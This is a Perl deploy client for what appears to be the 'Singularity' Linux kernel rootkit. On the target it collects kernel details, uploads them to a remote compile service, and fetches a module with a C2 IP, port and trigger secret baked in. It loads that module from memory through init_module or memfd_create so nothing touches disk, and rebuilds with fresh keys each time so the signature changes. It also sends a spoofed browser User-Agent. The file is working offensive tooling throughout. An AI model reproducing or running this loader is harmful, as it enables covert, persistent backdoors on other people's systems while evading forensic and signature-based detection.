#!/usr/bin/perl
# deployer/client.pl — Singularity deploy client (Perl, stdlib only)
#
# Runs ON THE TARGET. No GCC, no kernel headers, no source tree needed.
# Collects kernel identity, asks the compile service to build the .ko,
# downloads the result, and loads it DIRECTLY FROM MEMORY — no file is
# written to disk at any point.
#
# Usage:
#   sudo perl client.pl --server http://OPIP:8099 [options]
#
# Options:
#   --server  <url>    compile-service base URL (required)
#   --token   <tok>    X-Token auth (or env CS_TOKEN)
#   --c2-ip   <ip>     C2 IP baked into the .ko
#   --c2-port <port>   C2 port baked into the .ko  (default 8443)
#   --name    <name>   module name                 (default net_core_helper)
#   --secret  <32b>    trigger secret              (default from env TRIGGER_SECRET)
#   --headers          upload local kernel headers first (requires root)
#   --out     <file>   write .ko to file instead of memload (debug only)
#   --timeout <sec>    build timeout               (default 900)
#
# Exit codes: 0 ok, 1 memload fail, 2 service error, 3 checksum fail, 4 no headers
#
# Syscall numbers (x86_64):
#   175 = init_module(umod, len, uargs)   -- direct memory load, preferred
#   313 = finit_module(fd, uargs, flags)  -- fd-based fallback
#   319 = memfd_create(name, flags)
#   3   = close(fd)
#   8   = lseek(fd, offset, whence)
#   1   = write(fd, buf, count)
$SIG{PIPE} = 'IGNORE';     # prevent SIGPIPE from killing process on broken SSH pipe
$| = 1;                     # autoflush STDOUT

use strict;
use warnings;
use Socket qw(AF_INET SOCK_STREAM inet_aton pack_sockaddr_in);
use POSIX  qw(EEXIST);
# Digest::SHA for checksum verification (loaded lazily via eval in $sha256_fn setup)

# ── syscall numbers (x86_64 Linux) ──────────────────────────────────────────
use constant {
    NR_write        => 1,
    NR_close        => 3,
    NR_lseek        => 8,
    NR_init_module  => 175,
    NR_finit_module => 313,
    NR_memfd_create => 319,
};

# ── sha256 (Digest::SHA → Digest::SHA::PurePerl → sha256sum binary) ─────────
my $sha256_fn;
eval { require Digest::SHA; $sha256_fn = sub { Digest::SHA::sha256_hex($_[0]) }; 1 }
    or eval { require Digest::SHA::PurePerl;
              $sha256_fn = sub { Digest::SHA::PurePerl::sha256_hex($_[0]) }; 1 }
    or do {
        # Last resort: pipe through sha256sum binary (available on all Linux)
        $sha256_fn = sub {
            my ($data) = @_;
            my $f = "/tmp/.sha256_$$";
            open my $fh, '>', $f or return '';
            binmode $fh; print $fh $data; close $fh;
            my $out = `sha256sum "$f" 2>/dev/null`;
            unlink $f;
            return (split /\s+/, $out // '')[0] // '';
        };
        warn "[!] Digest::SHA missing — using sha256sum binary\n";
    };

# ── argument parsing ─────────────────────────────────────────────────────────
my %opt = (
    server    => '',
    token     => $ENV{CS_TOKEN} // '',
    'c2-ip'   => '',
    'c2-port' => '8443',
    name      => 'net_core_helper',
    secret    => $ENV{TRIGGER_SECRET} // '',
    timeout   => $ENV{CS_TIMEOUT} // 7200,
    out       => '',
    headers   => 0,
    # test: after loading, POST /test/<kver> to run battery.sh on target
    test      => 0,          # --test: trigger battery test after load
    'ssh-host'=> '',         # target VM for battery test (default: build server)
    'ssh-user'=> 'lab',
    'ssh-key' => '',
    'ssh-port'=> 22,
);
while (@ARGV) {
    my $k = shift @ARGV;
    $k =~ s/^--//;
    if ($k eq 'headers' || $k eq 'test') { $opt{$k} = 1; next }
    $opt{$k} = shift @ARGV;
}
die "[x] --server required\n" unless $opt{server};
die "[x] must run as root for memload\n" if !$opt{out} && $> != 0;

# ── helpers ───────────────────────────────────────────────────────────────────
sub _fmt_age {
    my ($s) = @_;
    return $s < 60      ? "${s}s"
         : $s < 3600    ? int($s/60)."m"
         : $s < 86400   ? int($s/3600)."h"
         : int($s/86400)."d";
}

# ── http helper ──────────────────────────────────────────────────────────────
sub http_request {
    my ($method, $url, %args) = @_;
    # parse url
    my ($scheme, $host, $port, $path) = $url =~ m{^(https?)://([^/:]+)(?::(\d+))?(.*)$};
    $port //= ($scheme eq 'https' ? 443 : 80);
    $path ||= '/';

    # open socket (plain HTTP only — use an HTTPS proxy for production)
    my $sock;
    socket($sock, AF_INET, SOCK_STREAM, 0) or die "[x] socket: $!\n";
    my $addr = inet_aton($host) or die "[x] cannot resolve $host\n";
    connect($sock, pack_sockaddr_in($port, $addr)) or die "[x] connect $host:$port: $!\n";

    my $body   = $args{body}   // '';
    my $ctype  = $args{ctype}  // 'application/json';
    my $token  = $args{token}  // '';
    my $hdr    = "$method $path HTTP/1.0\r\n"
               . "Host: $host:$port\r\n"
               . "User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0\r\n"
               . ($token ? "X-Token: $token\r\n" : '')
               . ($body   ? "Content-Type: $ctype\r\nContent-Length: ".length($body)."\r\n" : '')
               . "\r\n";
    my $req = $hdr . $body;
    syswrite($sock, $req, length($req));   # syswrite bypasses Perl IO buffering
    shutdown($sock, 1);

    my $resp = '';
    while (1) {
        my $n = sysread($sock, my $buf, 65536);
        last unless defined $n && $n > 0;
        $resp .= $buf;
    }
    close $sock;

    my ($status_line, $rest) = split /\r\n/, $resp, 2;
    my ($status) = $status_line =~ /HTTP\/\S+\s+(\d+)/;
    my ($resp_hdr, $resp_body) = split /\r\n\r\n/, $rest, 2;
    return ($status + 0, $resp_body // '');
}

sub api_json {
    my ($method, $url, $payload) = @_;
    my $body = $payload ? encode_json($payload) : '';
    my ($st, $raw) = http_request($method, $url,
        body  => $body,
        ctype => 'application/json',
        token => $opt{token},
    );
    return ($st, decode_json($raw));
}

# ── minimal JSON encode/decode (stdlib only) ─────────────────────────────────
my $JSON_PP;
eval { require JSON::PP; $JSON_PP = JSON::PP->new->utf8; 1 };

sub encode_json {
    my ($ref) = @_;
    if (ref $ref eq 'HASH') {
        my @pairs;
        for my $k (sort keys %$ref) {
            my $v = $ref->{$k};
            my $jv;
            if    (ref $v eq 'HASH')                   { $jv = encode_json($v) }
            elsif (!ref $v && $v =~ /^\d+$/)           { $jv = $v }
            elsif (!ref $v && $v eq '1' && $k =~ /has_|upload/) { $jv = 'true' }
            elsif (!ref $v && $v eq ''  && $k =~ /has_/)        { $jv = 'false' }
            else                                       { $jv = qq("$v") }
            push @pairs, qq("$k":$jv);
        }
        return '{' . join(',', @pairs) . '}';
    }
    return qq("$ref");
}

sub decode_json {
    my ($raw) = @_;
    if ($JSON_PP) {
        my $obj = eval { $JSON_PP->decode($raw) };
        return $obj if ref $obj eq 'HASH';
    }
    # minimal fallback: just extract top-level string/number values
    my %h;
    while ($raw =~ /"([^"]+)"\s*:\s*(?:"([^"]*)"|(\d+)|true|false)/g) {
        $h{$1} = defined $2 ? $2 : $3 // '';
    }
    return \%h;
}

# ── recon: collect kernel identity ───────────────────────────────────────────
sub kernel_info {
    chomp(my $rel  = `uname -r`);
    chomp(my $arch = `uname -m`);
    my $has_hdr = -d "/lib/modules/$rel/build" ? 1 : 0;
    my $distro  = '';
    if (open my $f, '<', '/etc/os-release') {
        while (<$f>) { if (/^PRETTY_NAME="?([^"\n]+)/) { $distro = $1; last } }
    }
    return { kernel => $rel, machine => $arch,
             has_headers => $has_hdr ? 'true' : 'false',
             distro => $distro };
}

# ── header upload (optional) ─────────────────────────────────────────────────
sub upload_headers {
    my ($kver) = @_;
    # compile_service expects the archive to unpack as build/include etc.
    # Strategy:
    #   1. resolve $build symlink → actual source tree (may span 2 packages)
    #   2. cp -rL into a temp dir under the name "build" (dereferences all symlinks)
    #   3. tar -cz -C $tmp build  →  archive has "build/" prefix compile_service wants
    my $build = "/lib/modules/$kver/build";
    die "[x] no headers at $build\n" unless -d $build;

    # Create temp staging directory
    my $tmp = "/tmp/.hdrstage_$$";
    system("rm -rf $tmp; mkdir -p $tmp") == 0 or die "[x] mkdir tmp failed\n";

    print "[*] resolving+copying headers for $kver (this may take a minute)…\n";
    # cp -rL follows ALL symlinks recursively — works on split Ubuntu headers
    # and CentOS kernels/ trees alike.  Produces a self-contained real-file tree.
    my $rc = system("cp -rL $build/. $tmp/build/ 2>/dev/null");
    # On split Ubuntu: build/ → generic pkg, but scripts/ missing → also copy base
    my $kbase = $kver; $kbase =~ s/-generic$//;
    if (-d "/usr/src/linux-headers-$kbase" && $kbase ne $kver) {
        system("cp -rLn /usr/src/linux-headers-$kbase/. $tmp/build/ 2>/dev/null");
    }
    die "[x] cp failed\n" unless -d "$tmp/build/include";

    print "[*] tarring staged headers…\n";
    my $tar = `tar -czf - -C $tmp build 2>/dev/null`;
    system("rm -rf $tmp");
    die "[x] empty header tar\n" unless length($tar) > 65536;

    print "[*] uploading " . length($tar) . " bytes\n";
    my ($st, $body) = http_request('POST', "$opt{server}/headers/$kver",
        body  => $tar,
        ctype => 'application/octet-stream',
        token => $opt{token},
    );
    die "[x] header upload failed ($st): $body\n" unless $st == 200;
    print "[+] headers uploaded — $(grep -o 'vermagic.*' <<< $body 2>/dev/null)\n";
}

# ── in-memory module load ─────────────────────────────────────────────────────
sub memload {
    my ($ko) = @_;          # scalar containing raw .ko bytes

    # Perl string literals are read-only; syscall() needs mutable scalars.
    my $uargs    = "\0";     # init_module / finit_module uargs (empty)
    my $mfd_name = "ko\0";  # memfd name
    my $flags    = 0;

    # ── 1. init_module(ptr, len, uargs) ── direct from memory, preferred
    # Perl passes scalar as C char* — $ko bytes reach kernel directly.
    # Confirmed: kprobe registration works on 4.4+ via this path
    # (unlike finit_module+memfd which silently skips kprobes on 4.4).
    my $ret = syscall(NR_init_module, $ko, length($ko), $uargs);
    return 0 if $ret == 0;
    my $err1 = $! + 0;
    return 0 if $err1 == EEXIST;    # already loaded — treat as success

    # ── 2. fallback: memfd_create + write + finit_module ──────────────
    my $mfd = syscall(NR_memfd_create, $mfd_name, $flags);
    return $err1 if $mfd < 0;

    my $off = 0;
    while ($off < length($ko)) {
        my $chunk = substr($ko, $off, 65536);
        my $n = syscall(NR_write, $mfd, $chunk, length($chunk));
        if ($n <= 0) { syscall(NR_close, $mfd); return $err1 }
        $off += $n;
    }
    syscall(NR_lseek, $mfd, 0, 0);
    $ret = syscall(NR_finit_module, $mfd, $uargs, $flags);
    my $err2 = $! + 0;
    syscall(NR_close, $mfd);
    return 0 if $ret == 0;
    return 0 if $err2 == EEXIST;
    return $err2;
}

# ── main ──────────────────────────────────────────────────────────────────────
my $info = kernel_info();
printf "[*] kernel %s (%s, %s)\n", $info->{kernel}, $info->{machine},
       $info->{distro} || 'unknown';

# upload headers if requested / needed
if ($opt{headers}) {
    upload_headers($info->{kernel});
} else {
    # check if service has headers
    my ($st, $body) = api_json('GET', "$opt{server}/info");
    if ($st == 200 && $body->{needs_headers} && !$info->{has_headers}) {
        print "[!] service needs headers — rerun with --headers (as root)\n";
        exit 4;
    }
}

# submit build — always fresh (no cache; every build = new keys = different signature)
my %cfg = (MODULE_NAME => $opt{name});
$cfg{C2_IP}         = $opt{'c2-ip'}   if $opt{'c2-ip'};
$cfg{C2_PORT}       = $opt{'c2-port'} if $opt{'c2-port'};
$cfg{TRIGGER_SECRET} = $opt{secret}   if $opt{secret};
if (!$cfg{TRIGGER_SECRET}) {
    print "[x] TRIGGER_SECRET required: pass --secret or export TRIGGER_SECRET\n";
    exit 2;
}
if (length($cfg{TRIGGER_SECRET}) != 32) {
    print "[x] TRIGGER_SECRET must be exactly 32 bytes (got ",
          length($cfg{TRIGGER_SECRET}), ")\n";
    exit 2;
}

# Show build/test history for this kernel (informational only — always rebuild for fresh keys)
{
    my ($hst, $hist) = api_json('GET', "$opt{server}/status/$info->{kernel}");
    if ($hst == 200 && $hist->{build_count}) {
        my $bc   = $hist->{build_count};
        my $lt   = $hist->{builds} ? $hist->{builds}[-1]{t} : 0;
        my $age  = $lt ? _fmt_age(time() - $lt) : '?';
        my $test_info = '';
        if ($hist->{last_test} && defined $hist->{last_test}{pass}) {
            my $tp = $hist->{last_test}{pass};
            my $tt = $hist->{last_test}{total} // '?';
            my $ta = _fmt_age(time() - ($hist->{last_test}{t} // 0));
            $test_info = ", last tested $tp/$tt ($ta)";
        }
        printf "[i] %s: built %d time(s), last %s ago%s\n",
            $info->{kernel}, $bc, $age, $test_info;
        printf "[i] building fresh — new keys = different signature each time\n";
    } else {
        printf "[i] %s: first build\n", $info->{kernel};
    }
}

print "[*] submitting build for $info->{kernel}…\n";
my ($st, $res) = api_json('POST', "$opt{server}/build",
    { kernel => $info->{kernel}, machine => $info->{machine},
      distro => $info->{distro}, config => \%cfg });
die "[x] build submit failed: $st\n" unless $st == 200 || $st == 202;

my $job = $res->{job} or die "[x] no job id in response\n";
print "[*] job $job — waiting for build…\n";

# poll
 my $deadline = $opt{timeout} > 0 ? time() + $opt{timeout} : 1e18;
 my $state = '';
 while (time() < $deadline) {
    sleep 3;
    ($st, $res) = api_json('GET', "$opt{server}/job/$job");
    $state = $res->{state} // '';
    printf "[.] %s\n", $state;
    last if $state eq 'done' || $state eq 'failed';
}
if ($state ne 'done') {
    if ($state eq 'failed') {
        my $err = $res->{error};
        if (ref $err eq 'HASH') {
            printf "[x] %s: %s\n", $err->{code} // 'FAILED', $err->{message} // '';
            my $run = $err->{run_url} // (ref $res->{test} eq 'HASH' ? $res->{test}{run_url} : undef);
            print "[i] CI run: $run\n" if $run;
        } else {
            print "[x] build failed: " . ($err // 'unknown') . "\n";
        }
        my $checks = $res->{checks};
        if (ref $checks eq 'ARRAY') {
            for my $c (@$checks) {
                next unless ref $c eq 'HASH';
                my $idx = $c->{index} // '?';
                my $cid = $c->{id} // '?';
                my $name = $c->{name} // '?';
                if (($c->{status} // '') eq 'fail') {
                    my $d = $c->{detail} // '';
                    print "  [FAIL] #$idx $cid: $name" . ($d ? " — $d" : "") . "\n";
                } else {
                    print "  [pass] #$idx $cid: $name\n";
                }
            }
        }
    }
    print defined $res->{log_tail} ? $res->{log_tail} : '';
    exit 2;
}

# download
print "[*] downloading .ko…\n";
my ($dl_st, $ko_bytes) = http_request('GET', "$opt{server}$res->{url}",
    token => $opt{token});
die "[x] download failed: $dl_st\n" unless $dl_st == 200;

# verify
my $sha = $sha256_fn->($ko_bytes);
if ($sha ne ($res->{sha256} // '')) {
    printf "[x] sha256 mismatch: got %s expected %s\n", $sha, $res->{sha256}//'';
    exit 3;
}
printf "[+] %d bytes, sha256 %s…\n", length($ko_bytes), substr($sha, 0, 16);

# load
if ($opt{out}) {
    # debug mode: write to disk
    open my $f, '>', $opt{out} or die "[x] cannot write $opt{out}: $!\n";
    binmode $f;
    print $f $ko_bytes;
    close $f;
    printf "[+] written to %s — load with: sudo insmod %s\n", $opt{out}, $opt{out};
} else {
    # production: load from memory, nothing on disk
    print "[*] loading from memory (init_module, no disk write)…\n";
    my $err = memload($ko_bytes);
    if ($err == 0) {
        print "[+] module loaded — zero files written to disk\n";
    } else {
        require POSIX;
        my $name = POSIX::strerror($err) // "errno $err";
        print "[x] memload failed: $name\n";
        exit 1;
    }
}

# ── optional battery test ─────────────────────────────────────────────────────
# --test: POST /test/<kver> to compile_service which SSHes to target and runs
# battery.sh. Use when you want to verify all 17 features after loading.
if ($opt{test}) {
    my $test_host = $opt{'ssh-host'} || do {
        # default: test on this machine (most common: deploy + test same target)
        my $h = `hostname -I 2>/dev/null | awk '{print \$1}'`; chomp $h; $h;
    };
    printf "[*] triggering battery test on %s…\n", $test_host;
    my %tbody = (
        ssh_host => $test_host,
        ssh_user => $opt{'ssh-user'},
        ssh_port => $opt{'ssh-port'} + 0,
    );
    $tbody{ssh_key} = $opt{'ssh-key'} if $opt{'ssh-key'};
    my ($tst, $tres) = api_json('POST',
        "$opt{server}/test/$info->{kernel}", \%tbody);
    if ($tst == 202) {
        printf "[i] test running (id %s) — poll: GET %s/status/%s\n",
            $tres->{test_id}//'?', $opt{server}, $info->{kernel};
    } else {
        printf "[!] test trigger failed: %d\n", $tst;
    }
}
